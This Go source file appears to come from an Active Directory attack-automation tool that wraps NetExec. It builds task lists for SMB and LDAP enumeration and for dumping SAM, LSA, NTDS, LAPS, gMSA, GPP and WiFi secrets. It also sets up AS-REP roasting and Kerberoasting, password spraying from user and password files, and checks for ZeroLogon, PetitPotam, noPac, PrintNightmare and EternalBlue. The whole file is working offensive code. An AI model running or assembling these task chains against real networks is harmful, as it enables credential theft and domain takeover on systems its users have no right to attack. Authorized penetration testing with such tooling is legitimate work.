package main

// protoOK returns true if the protocol authenticated in preflight (or if preflight
// wasn't run, in which case we assume alive).
func protoOK(cfg Config, proto string) bool {
	if cfg.ProtoAlive == nil {
		return true
	}
	ok, exists := cfg.ProtoAlive[proto]
	return exists && ok
}

// buildTasks generates the full task list for the given config, gated by which
// protocols authenticated during preflight.
func buildTasks(cfg Config) []Task {
	t := cfg.Target
	tasks := []Task{}

	// ── Enumeration ─────────────────────────────────────────

	if protoOK(cfg, "smb") {
		tasks = append(tasks,
			nxcTask("RID Brute", "enum", "enum_rid_brute.txt", "smb", t, cfg, "--rid-brute"),
			nxcTask("SMB Shares", "enum", "enum_shares.txt", "smb", t, cfg, "--shares"),
			nxcTask("Pass Policy", "enum", "enum_pass_policy.txt", "smb", t, cfg, "--pass-pol"),
			nxcTask("Logged On Users", "enum", "enum_loggedon.txt", "smb", t, cfg, "--loggedon-users"),
			nxcTask("Local Groups", "enum", "enum_local_groups.txt", "smb", t, cfg, "--local-groups"),
			nxcTask("SMB Users", "enum", "enum_smb_users.txt", "smb", t, cfg, "--users"),
			nxcTask("Disks", "enum", "enum_disks.txt", "smb", t, cfg, "--disks"),
		)
	}
	if protoOK(cfg, "ldap") {
		tasks = append(tasks,
			nxcTask("LDAP Users & Groups", "enum", "enum_users_groups.txt", "ldap", t, cfg, "--users", "--groups"),
			nxcTask("Unconstrained Delegation", "enum", "enum_unconstrained_deleg.txt", "ldap", t, cfg, "--trusted-for-delegation"),
			nxcTask("Password Not Required", "enum", "enum_passwd_notreqd.txt", "ldap", t, cfg, "--password-not-required"),
			nxcTask("User Descriptions", "enum", "enum_user_desc.txt", "ldap", t, cfg, "-M", "get-desc-users"),
			nxcTask("LDAP Signing Check", "enum", "enum_ldap_signing.txt", "ldap", t, cfg, "-M", "ldap-checker"),
			nxcTask("AD Subnets", "enum", "enum_subnets.txt", "ldap", t, cfg, "-M", "subnets"),
			nxcTask("DACL Read", "enum", "enum_dacl.txt", "ldap", t, cfg, "-M", "daclread"),
			nxcTask("Group Membership", "enum", "enum_groupmembership.txt", "ldap", t, cfg, "-M", "groupmembership"),
		)
	}

	// ── Modules ─────────────────────────────────────────────

	if protoOK(cfg, "smb") {
		tasks = append(tasks,
			nxcTask("WebDAV", "modules", "mod_webdav.txt", "smb", t, cfg, "-M", "webdav"),
			nxcTask("Enum AV/EDR", "modules", "mod_enum_av.txt", "smb", t, cfg, "-M", "enum_av"),
			nxcTask("GPP Passwords", "modules", "mod_gpp_password.txt", "smb", t, cfg, "-M", "gpp_password"),
			nxcTask("GPP AutoLogon", "modules", "mod_gpp_autologin.txt", "smb", t, cfg, "-M", "gpp_autologin"),
			nxcTask("Scheduled Tasks", "modules", "mod_schtask_as.txt", "smb", t, cfg, "-M", "schtask_as"),
			nxcTask("WiFi Passwords", "modules", "mod_wifi.txt", "smb", t, cfg, "-M", "wifi"),
		)
	}
	if protoOK(cfg, "ldap") {
		tasks = append(tasks,
			nxcTask("MachineAccountQuota", "modules", "mod_maq.txt", "ldap", t, cfg, "-M", "maq"),
			nxcTask("AD Certificate Services", "modules", "mod_adcs.txt", "ldap", t, cfg, "-M", "adcs"),
			nxcTask("BloodHound Collection", "modules", "mod_bloodhound.txt", "ldap", t, cfg, "-M", "bloodhound", "-o", "COLLECTION_METHOD=All"),
			nxcTask("Tombstone Query", "modules", "mod_tombstone.txt", "ldap", t, cfg, "-M", "tombstone", "-o", "ACTION=query"),
		)
	}
	if protoOK(cfg, "mssql") {
		tasks = append(tasks,
			nxcTask("Spider Plus", "modules", "mod_spider_plus.txt", "mssql", t, cfg, "-M", "spider_plus", "-o", "DOWNLOAD_FLAG=True"),
			nxcTask("MSSQL Privs", "modules", "mod_mssql_priv.txt", "mssql", t, cfg, "-M", "mssql_priv"),
		)
	}

	// ── Secrets & Credentials ───────────────────────────────

	if protoOK(cfg, "smb") {
		tasks = append(tasks,
			nxcTask("SAM Dump", "secrets", "sec_sam.txt", "smb", t, cfg, "--sam"),
			nxcTask("LSA Dump", "secrets", "sec_lsa.txt", "smb", t, cfg, "--lsa"),
			nxcTask("NTDS Dump (ntdsutil)", "secrets", "sec_ntds.txt", "smb", t, cfg, "-M", "ntdsutil"),
		)
	}
	if protoOK(cfg, "ldap") {
		tasks = append(tasks,
			nxcTask("LAPS Passwords", "secrets", "sec_laps.txt", "ldap", t, cfg, "-M", "laps"),
			nxcTask("gMSA Passwords", "secrets", "sec_gmsa.txt", "ldap", t, cfg, "--gmsa"),
		)
	}

	// ── Kerberos ────────────────────────────────────────────

	if protoOK(cfg, "ldap") {
		tasks = append(tasks,
			nxcTask("ASREProast", "kerberos", "kerb_asreproast.txt", "ldap", t, cfg, "--asreproast", "kerb_asreproast_hashes.txt"),
			nxcTask("Kerberoast", "kerberos", "kerb_kerberoast.txt", "ldap", t, cfg, "--kerberoasting", "kerb_kerberoast_hashes.txt"),
		)
	}

	// ── Password Spraying ───────────────────────────────────

	if cfg.UserFile != "" && cfg.PassFile != "" {
		tasks = append(tasks, Task{
			Name:     "Password Spray (continue-on-success)",
			Category: "spray",
			Protocol: "smb",
			Command:  "nxc",
			Args:     buildSprayArgs("smb", t, cfg.UserFile, cfg.PassFile, cfg, true),
			OutFile:  "spray_combos.txt",
		})
		tasks = append(tasks, Task{
			Name:     "Password Spray (no-bruteforce)",
			Category: "spray",
			Protocol: "smb",
			Command:  "nxc",
			Args:     buildSprayArgs("smb", t, cfg.UserFile, cfg.PassFile, cfg, false),
			OutFile:  "spray_nobrute.txt",
		})
	} else if cfg.UserFile != "" && cfg.Pass != "" {
		tasks = append(tasks, Task{
			Name:     "Password Spray (single pass, no-bruteforce)",
			Category: "spray",
			Protocol: "smb",
			Command:  "nxc",
			Args:     buildSinglePassSprayArgs("smb", t, cfg.UserFile, cfg.Pass, cfg),
			OutFile:  "spray_single.txt",
		})
	}

	// ── Vulnerability Checks ────────────────────────────────
	// Run last so enum/secrets/modules finish first. 30s timeout per check —
	// they're yes/no, if unresponsive by then the target is patched or filtered.

	if protoOK(cfg, "smb") {
		vulnTimeout := 30
		vulns := []Task{
			nxcTask("ZeroLogon (CVE-2020-1472)", "vulns", "vuln_zerologon.txt", "smb", t, cfg, "-M", "zerologon"),
			nxcTask("PetitPotam", "vulns", "vuln_petitpotam.txt", "smb", t, cfg, "-M", "petitpotam"),
			nxcTask("noPac / sAMAccountName", "vulns", "vuln_nopac.txt", "smb", t, cfg, "-M", "nopac"),
			nxcTask("PrintNightmare", "vulns", "vuln_printnightmare.txt", "smb", t, cfg, "-M", "printnightmare"),
			nxcTask("Print Spooler", "vulns", "vuln_spooler.txt", "smb", t, cfg, "-M", "spooler"),
			nxcTask("MS17-010 (EternalBlue)", "vulns", "vuln_ms17010.txt", "smb", t, cfg, "-M", "ms17-010"),
		}
		for i := range vulns {
			vulns[i].TimeoutSec = vulnTimeout
		}
		tasks = append(tasks, vulns...)
	}

	return tasks
}

func buildSprayArgs(protocol, target, userFile, passFile string, cfg Config, continueOnSuccess bool) []string {
	args := []string{protocol, target, "-u", userFile, "-p", passFile}
	if cfg.Domain != "" {
		args = append(args, "-d", cfg.Domain)
	}
	if continueOnSuccess {
		args = append(args, "--continue-on-success")
	} else {
		args = append(args, "--no-bruteforce")
	}
	return args
}

func buildSinglePassSprayArgs(protocol, target, userFile, pass string, cfg Config) []string {
	args := []string{protocol, target, "-u", userFile, "-p", pass}
	if cfg.Domain != "" {
		args = append(args, "-d", cfg.Domain)
	}
	args = append(args, "--no-bruteforce")
	return args
}
